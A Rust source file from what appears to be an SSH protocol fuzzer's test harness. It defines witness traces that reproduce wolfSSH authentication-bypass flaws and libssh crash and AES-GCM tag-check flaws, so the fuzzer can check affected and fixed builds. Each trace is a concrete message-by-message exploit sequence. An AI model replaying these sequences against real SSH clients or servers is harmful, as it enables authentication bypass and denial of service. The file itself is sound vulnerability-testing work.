//! Witness traces for the SSH vulnerability catalogue
//! (`puffin-build/vendors/<vendor>/vulnerabilities.toml`).
//!
//! Each `#[puffin::witness("<ID>")]` function returns a `Trace` that triggers the catalogue
//! entry's oracle on an affected PUT and nothing on a fixed one; it auto-registers at link time
//! (linkme), so there is no per-CVE test to write. The catalogue test
//! (`sshpuffin/tests/catalogue.rs`) runs every witness on every PUT of the binary and checks the
//! outcome against the PUT's catalogue state.

use puffin::agent::{AgentDescriptor, AgentName};
use puffin::term;
use puffin::trace::{InputAction, OutputAction, Trace};

use crate::protocol::{AgentType, SshDescriptorConfig, SshProtocolTypes};
use crate::ssh::fn_impl::*;
use crate::ssh::seeds::{
    seed_client_attacker_full_aesgcm, seed_client_attacker_rekey_dh_group16,
    seed_client_attacker_rekey_guess,
};

/// CVE-2025-14942 — the wolfSSH client's key-exchange state machine accepts user-authentication
/// messages out of order, during key exchange (CWE-287; wolfSSH <= 1.4.21, fixed in 1.4.22 by
/// wolfSSL/wolfssh#855). The vulnerable `IsMessageAllowedClient` defaults to allow, so a
/// USERAUTH_SUCCESS received while the client is still keying is accepted; the fixed client rejects
/// auth-range messages until key exchange has completed and a user-auth request has been sent.
///
/// The attacker plays the server against a real wolfSSH CLIENT PUT: banner and KEXINIT, so the
/// client sends KEX_ECDH_INIT and starts keying, then one cleartext USERAUTH_SUCCESS before any
/// KEXDH reply. The vulnerable client reaches SERVER_USERAUTH_ACCEPT_DONE while still keying: the
/// harness raises `auth_while_keying` and the claim oracle reports "Authentication bypass". The
/// fixed client rejects the message.
#[puffin::witness("CVE-2025-14942")]
pub fn witness_cve_2025_14942(client: AgentName) -> Trace<SshProtocolTypes> {
    // The server KEXINIT of the AES-GCM seeds: algorithms the wolfSSH client accepts.
    let server_kexinit = term! { fn_server_kexinit_aesgcm((fn_placeholder_16bytes)) };

    Trace {
        prior_traces: vec![],
        descriptors: vec![AgentDescriptor::from_config(
            client,
            SshDescriptorConfig {
                typ: AgentType::Client,
                try_reuse: false,
                ..Default::default()
            },
        )],
        steps: vec![
            OutputAction::new_step(client), // client banner
            InputAction::new_step(client, term! { fn_banner(fn_puffin_banner) }),
            OutputAction::new_step(client), // client KEXINIT
            InputAction::new_step(client, term! { fn_packet((@server_kexinit)) }),
            OutputAction::new_step(client), // client KEX_ECDH_INIT: now keying
            // Out of order: a cleartext USERAUTH_SUCCESS during the key exchange.
            InputAction::new_step(client, term! { fn_packet((fn_user_auth_success)) }),
            OutputAction::new_step(client),
        ],
        ..Default::default()
    }
}

/// CVE-2025-11625 — wolfSSH client host-authentication bypass (CWE-287; wolfSSH <= 1.4.20, fixed in
/// 1.4.21 by wolfSSL/wolfssh#840). The client accepts a NEWKEYS before any KEX_ECDH_REPLY: the
/// vulnerable `DoNewKeys` clears the keying flag unconditionally, so the client leaves its
/// `while (ssh->isKeying)` loop and reaches CONNECT_KEYED without ever running `DoKexDhReply`,
/// where the server's host-key signature over H is verified. It then proceeds to user
/// authentication over an unencrypted transport. The fix splits the keying flag into SELF/PEER bits
/// and rejects a NEWKEYS received while the client is still self-keying.
///
/// The attacker plays the server against a real wolfSSH CLIENT PUT: banner and KEXINIT, so the
/// client sends KEX_ECDH_INIT and starts keying, then one cleartext NEWKEYS instead of a
/// KEX_ECDH_REPLY. The vulnerable client reaches CONNECT_KEYED with no host key checked: the
/// harness raises `host_auth_skipped` and the claim oracle reports "Host authentication bypass".
/// The fixed client rejects the NEWKEYS.
#[puffin::witness("CVE-2025-11625")]
pub fn witness_cve_2025_11625(client: AgentName) -> Trace<SshProtocolTypes> {
    let server_kexinit = term! { fn_server_kexinit_aesgcm((fn_placeholder_16bytes)) };

    Trace {
        prior_traces: vec![],
        descriptors: vec![AgentDescriptor::from_config(
            client,
            SshDescriptorConfig {
                typ: AgentType::Client,
                try_reuse: false,
                ..Default::default()
            },
        )],
        steps: vec![
            OutputAction::new_step(client), // client banner
            InputAction::new_step(client, term! { fn_banner(fn_puffin_banner) }),
            OutputAction::new_step(client), // client KEXINIT
            InputAction::new_step(client, term! { fn_packet((@server_kexinit)) }),
            OutputAction::new_step(client), // client KEX_ECDH_INIT: now keying
            // Out of order: a cleartext NEWKEYS before any KEX_ECDH_REPLY, so no host key is
            // shown.
            InputAction::new_step(client, term! { fn_packet((fn_new_keys)) }),
            OutputAction::new_step(client),
        ],
        ..Default::default()
    }
}

/// WOLFSSH-F-7628 — the wolfSSH client accepts connection-protocol messages (ID >= 80) before key
/// exchange (no CVE; wolfSSH 1.4.22 to 1.5.0, fixed in 1.6.0 by wolfSSL/wolfssh#1147, wolfSSL's
/// issue F-7628). The CVE-2025-14942 fix (#855) rewrote `IsMessageAllowedClient` and applied its
/// rejection of such messages before user authentication only from CONNECT_KEYED on, so before
/// keying they pass; `DoChannelSuccess` then sets `serverState = SERVER_DONE`. The fix drops that
/// lower bound.
///
/// The CVE-2025-14942 witness with a channel message in place of its USERAUTH_SUCCESS: the
/// attacker plays the server against a real wolfSSH CLIENT PUT, banner and KEXINIT, so the client
/// sends KEX_ECDH_INIT and starts keying, then one cleartext CHANNEL_SUCCESS before any KEXDH
/// reply. The vulnerable client reaches SERVER_DONE, past SERVER_USERAUTH_ACCEPT_DONE, while still
/// keying: the harness raises `auth_while_keying` and the claim oracle reports "Authentication
/// bypass". The fixed client (and 1.4.21, before #855) rejects the message.
#[puffin::witness("WOLFSSH-F-7628")]
pub fn witness_wolfssh_f_7628(client: AgentName) -> Trace<SshProtocolTypes> {
    let server_kexinit = term! { fn_server_kexinit_aesgcm((fn_placeholder_16bytes)) };

    Trace {
        prior_traces: vec![],
        descriptors: vec![AgentDescriptor::from_config(
            client,
            SshDescriptorConfig {
                typ: AgentType::Client,
                try_reuse: false,
                ..Default::default()
            },
        )],
        steps: vec![
            OutputAction::new_step(client), // client banner
            InputAction::new_step(client, term! { fn_banner(fn_puffin_banner) }),
            OutputAction::new_step(client), // client KEXINIT
            InputAction::new_step(client, term! { fn_packet((@server_kexinit)) }),
            OutputAction::new_step(client), // client KEX_ECDH_INIT: now keying
            // Out of order: a cleartext connection-protocol message during the key exchange.
            InputAction::new_step(
                client,
                term! { fn_packet((fn_channel_success((fn_channel_id_0)))) },
            ),
            OutputAction::new_step(client),
        ],
        ..Default::default()
    }
}

/// CVE-2023-1667 — libssh SERVER NULL-pointer dereference during rekeying with KEX "algorithm
/// guessing" (CWE-476; libssh 0.9.1–0.9.6 and 0.10.0–0.10.4, fixed in 0.9.7 / 0.10.5). KEXINIT
/// state was keyed only on the presence of the methods fields and `first_kex_packet_follows` was
/// handled only partially: a post-authentication, client-initiated rekey whose KEXINIT sets the
/// flag (RFC 4253 §7.1) makes the server dereference a NULL kex-methods pointer and crash.
///
/// The attacker plays the client against a real libssh SERVER PUT: initial KEX + NEWKEYS, then
/// publickey auth (libssh's packet filter only admits a rekey KEXINIT once the connection is
/// established), then the rekey KEXINIT with the flag set. An affected server crashes (SEGV); a
/// fixed one survives.
#[puffin::witness("CVE-2023-1667")]
pub fn witness_cve_2023_1667(server: AgentName) -> Trace<SshProtocolTypes> {
    seed_client_attacker_rekey_guess(server)
}

/// CVE-2021-3634 — libssh heap buffer over-read/over-write on a rekey that changes the KEX digest
/// size (CWE-787; libssh 0.9.1–0.9.5 per the advisory, and 0.8 too, fixed in 0.9.6). `session_id`
/// and the secret hash shared one length field, `digest_len`: a rekey to a KEX with a larger digest
/// leaves the session id buffer sized for the first KEX while `digest_len` grows, and
/// `ssh_packet_set_newkeys` copies the session id with the new length.
///
/// The attacker plays the client against a real libssh SERVER PUT: a curve25519-sha256 handshake
/// (32-byte session id), publickey auth, then a rekey offering only group16-sha512 (64-byte
/// digest). An affected server over-reads on the rekey NEWKEYS (ASan heap-buffer-overflow); a fixed
/// one keeps the session id at its own length. Its first exchange uses aes256-gcm@openssh.com, so
/// it does not reach the rekey on 0.8 (the catalogue's `witness_versions`).
#[puffin::witness("CVE-2021-3634")]
pub fn witness_cve_2021_3634(server: AgentName) -> Trace<SshProtocolTypes> {
    seed_client_attacker_rekey_dh_group16(server)
}

/// CVE-2026-59847 — libssh with the OpenSSL backend does not check the AES-GCM tag (CWE-253;
/// libssh 0.9.0 to 0.11.4 and 0.12.0, fixed in 0.11.5 and 0.12.1): `evp_cipher_aead_decrypt` tests
/// `EVP_DecryptFinal`'s result with `rc < 0`, but it returns 0 on a tag mismatch, so a packet whose
/// tag does not verify is decrypted and processed. Found by puffin: the wire oracle's FR1 on libssh
/// 0.10.4, in DY-only campaigns (2026-12-02).
///
/// The witness reproduces the fuzzer's objective trace with **only pre-existing mapper symbols** —
/// no witness-only helper. It is the honest AES-GCM handshake of `seed_client_attacker_full_aesgcm`
/// with the two changes the DY search made:
///   1. The client KEXINIT *as delivered on the wire* sets `first_kex_packet_follows` and offers
///      only rsa-sha2-512. The copy folded into the session-key derivation (inside the sealed
///      step's precomputations) keeps the seed's value, so the server derives its session key over
///      a client identification string (I_C) that differs from the one the sealed packet is keyed
///      under.
///   2. The first sealed packet is the publickey USERAUTH_REQUEST the fuzzer sealed, keyed under
///      the un-flipped I_C.
/// The server therefore cannot verify the first sealed packet's AES-GCM tag under its own key. An
/// affected libssh server accepts the tag-invalid packet and answers it, and the wire oracle
/// reports FR1 "Unauthenticated input accepted"; a fixed server rejects it.
#[puffin::witness("CVE-2026-59847")]
pub fn witness_cve_2026_59847(server: AgentName) -> Trace<SshProtocolTypes> {
    use puffin::algebra::DYTerm;
    use puffin::trace::Action;

    let mut trace = seed_client_attacker_full_aesgcm(server);

    // (1) The wire KEXINIT: first_kex_packet_follows set, rsa-sha2-512 the only host-key algorithm.
    // The seed's key-derivation copy (cleared, 512+256) is untouched -> wire I_C != key I_C.
    let wire_kexinit = term! {
        fn_packet(fn_kex_init(
            fn_placeholder_16bytes,
            fn_kex_algos(fn_namelist_1(fn_algo_curve25519_sha256)),
            fn_sig_schemes(fn_namelist_1(fn_algo_rsa_sha2_512)),
            fn_enc_algos(fn_namelist_1(fn_algo_aes256_gcm)),
            fn_enc_algos(fn_namelist_1(fn_algo_aes256_gcm)),
            fn_mac_algos(fn_namelist_1(fn_algo_hmac_sha2_256)),
            fn_mac_algos(fn_namelist_1(fn_algo_hmac_sha2_256)),
            fn_comp_algos(fn_namelist_1(fn_algo_none)),
            fn_comp_algos(fn_namelist_1(fn_algo_none)),
            fn_namelist_empty,
            fn_namelist_empty,
            fn_true
        ))
    };
    let kexinit_step = trace
        .steps
        .iter()
        .position(|s| {
            matches!(&s.action, Action::Input(i)
            if i.recipe.to_string().contains("fn_kex_init(")
                && !i.recipe.to_string().contains("fn_encrypt_packet"))
        })
        .expect("the AES-GCM seed delivers a cleartext KEXINIT");
    if let Action::Input(input) = &mut trace.steps[kexinit_step].action {
        input.recipe = wire_kexinit;
    }

    // (2) Replace the first sealed packet's plaintext (the seed's SERVICE_REQUEST) with the
    // publickey USERAUTH_REQUEST the fuzzer sealed: the exact plaintext, so the ciphertext and
    // the server's garbage decryption under the mismatched key match the objective. The sealing
    // key/iv/counter and the precomputations stay the seed's (un-flipped I_C), so the tag does
    // not verify at the server.
    let bad_sig_hash = term! {
        fn_kex_exchange_hash(
            fn_puffin_id,
            fn_banner_id(fn_raw_message(fn_banner(fn_puffin_banner))),
            fn_dh_exponent_huge,
            fn_channel_pty_req,
            fn_channel_type_direct_tcpip,
            fn_ssh_bytes_empty,
            fn_host_honest_pubkey_bytes,
            fn_ecdh_shared_secret(fn_client_ecdh_privkey, fn_client_ecdh_pubkey)
        )
    };
    let auth_req = term! {
        fn_user_auth_request(
            fn_username_attacker_authorized,
            fn_ssh_connection,
            fn_method_publickey,
            fn_publickey_auth_data(
                fn_userauth_algo_rsa_sha2_256,
                fn_client_attacker_authorized_pubkey_blob,
                fn_userauth_algo_rsa_sha2_256,
                fn_sign_userauth_attacker_authorized(
                    fn_userauth_algo_rsa_sha2_256,
                    fn_session_id_from_hash((@bad_sig_hash)),
                    fn_username_attacker_authorized,
                    fn_ssh_connection,
                    fn_client_attacker_authorized_pubkey_blob
                )
            )
        )
    };
    let sealed = trace
        .steps
        .iter()
        .position(|s| matches!(&s.action, Action::Input(i) if i.recipe.to_string().contains("fn_encrypt_packet_aesgcm")))
        .expect("the AES-GCM seed has a sealed input");
    if let Action::Input(input) = &mut trace.steps[sealed].action {
        if let DYTerm::Application(_, args) = &mut input.recipe.term {
            args[0] = auth_req;
        }
    }
    trace.steps.truncate(sealed + 1);
    trace
}
